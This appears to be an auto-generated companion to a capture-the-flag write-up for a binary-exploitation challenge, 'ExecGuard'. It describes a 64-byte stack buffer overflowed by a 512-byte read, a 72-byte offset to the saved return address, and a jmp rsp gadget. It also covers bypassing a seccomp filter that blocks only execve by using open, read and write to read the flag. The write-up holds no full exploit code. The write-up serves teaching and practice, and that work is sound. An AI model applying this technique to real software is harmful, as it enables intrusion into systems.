# ExecGuard

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12E2B4C7871246E4`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: pwn/execguard/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/execguard/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

We've hardened this binary with a seccomp filter. execve is BLOCKED. You can't spawn a shell. ...right? nc 4446 Attachment: execguard (stripped binary)

## Concept

Open in Ghidra or use objdump -d execguard: Stack layout: Offset to saved RIP: 72 bytes After overwriting saved RIP with 0x401166 (jmp_rsp): ret executes → pops 0x401166 into RIP, RSP advances 8 bytes CPU jumps to 0x401166 → executes jmp *%rsp RSP now points at the bytes immediately following the saved RIP in the payload Execution lands on our shellcode

## Objective

Reproduce the documented solution for ExecGuard and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Checksec
- Analyze the seccomp filter
- Find jmp_rsp gadget
- Find BSS buffer

## Tools

netcat, python, checksec, objdump, file, ghidra

## Phases

### analysis: Checksec

No canary, no PIE, NX disabled → shellcode on the stack is possible.

```bash
checksec --file=execguard
Canary: No   PIE: No   NX: No
```

### analysis: Analyze the seccomp filter

Key finding: the filter only blocks execve (59) and execveat (322). open (2), read (0), and write (1) are all allowed.

Documented artifact:
$ seccomp-tools dump ./execguard
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000018  A = syscall_number
 0001: 0x15 0x00 0x01 0x0000003b  if (A == execve) goto 0002; else goto 0003
 0002: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0003: 0x15 0x00 0x01 0x00000142  if (A == execveat) goto 0004; else goto 0005
 0004: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0005: 0x06 0x00 0x00 0x7fff0000  return ALLOW

### analysis: Find jmp_rsp gadget

Fixed address 0x401166 — our trampoline to shellcode.

```bash
objdump -d execguard | grep -A1 "ff e4"
  401166:  ff e4   jmp *%rsp
```

### analysis: Find BSS buffer

Players can find it via objdump -s -j .bss execguard or by looking for the only global variable-sized gap in the BSS section.

**Expected:** $ nm execguard | grep bss    # (unstripped binary only)
404060  B bss_shellstr       ← 64-byte BSS buffer, fixed address

### analysis: Step 2 — Vulnerability Analysis

Open in Ghidra or use objdump -d execguard: Stack layout: Offset to saved RIP: 72 bytes After overwriting saved RIP with 0x401166 (jmp_rsp): ret executes → pops 0x401166 into RIP, RSP advances 8 bytes CPU jumps to 0x401166 → executes jmp *%rsp RSP now points at the bytes immediately following the saved RIP in the payload Execution lands on our shellcode

Documented artifact:
sub $0x40, %rsp       ; allocates 64 bytes
lea -0x40(%rbp), %rax ; buf = RBP-0x40
mov $0x200, %edx      ; read 512 bytes  ← overflow!
call read@plt

**Expected:** RBP-0x40 → buf[64]      (64 bytes)
RBP+0x00 → saved RBP    (8 bytes)
RBP+0x08 → saved RIP    (8 bytes)  ← overwrite with jmp_rsp addr

### exploitation: Step 3 — Seccomp Bypass Theory

The filter blocks execve and execveat to prevent shell spawning. But reading a file doesn't require exec at all: The filter only restricts *execution* primitives. File I/O is completely open.

**Expected:** open("flag.txt", O_RDONLY)  →  syscall 2   — NOT blocked
read(fd, buf, 64)            →  syscall 0   — NOT blocked
write(1, buf, n)             →  syscall 1   — NOT blocked

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `pwn/execguard/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/execguard/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
